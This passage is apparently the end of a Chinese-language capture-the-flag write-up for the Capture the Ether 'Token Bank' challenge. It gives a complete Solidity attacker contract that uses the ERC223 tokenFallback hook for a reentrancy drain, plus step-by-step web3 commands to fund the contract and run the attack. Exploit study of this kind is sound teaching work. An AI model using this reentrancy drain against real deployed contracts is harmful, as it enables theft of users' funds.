    function token() external returns (address);
    function balanceOf(address from) external returns (uint256);
    function isComplete() external view returns (bool);
    function withdraw(uint256 amount) external;
}
interface ISimpleERC223Token {
    function totalSupply() external returns (uint256);
    function balanceOf(address from) external returns (uint256);
    function transfer(address to, uint256 value) external returns (bool success);
}

contract TokenBankSolver {
    ITokenBankChallenge public challenge;
    ISimpleERC223Token public token;
    uint256 public balance = 500000000000000000000000;

    function TokenBankSolver(address _addr) public {
        challenge = ITokenBankChallenge(_addr);
        token = ISimpleERC223Token(challenge.token());
    }

    function attack() public returns(uint256) {
            token.transfer(challenge, balance);
            challenge.withdraw(balance);
    }

    function tokenFallback(address from, uint256 value, bytes) public {
            token.balanceOf(from);
            require(msg.sender == address(token));
            uint256 challengeLeftBalance = token.balanceOf(address(challenge));
            bool keepRecursing = challengeLeftBalance > 0;
            if (keepRecursing) {
                uint256 v = value < challengeLeftBalance? value: challengeLeftBalance;
                challenge.withdraw(v);
            }
    }

    function isComplete() public view returns(bool) {
        return challenge.isComplete();
    }
}
```

2. 将 Bank中的 balance 全部提换成 Token -> TokenBankChallenge.withdraw =>SimpleERC223Token
3. 设置 allowance : `allowance[from=player][msg.sender=player] =500000000000000000000000`
4. 将 player 的 Token 全部转到攻击合约上：

```
simpleERC223Token_contract.functions.transferFrom(player_account.address,to=attack_contract_address,value=500000000000000000000000)
```

5. 调用攻击合约的 attack 函数

这样就完成了攻击步骤

至此就全部做完了：

[![](./images/17.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2022-05-07-546f74bc3fe57882d2e2fc01a33c86dc-ee8770.png)

EOFCHECKSUM_OK
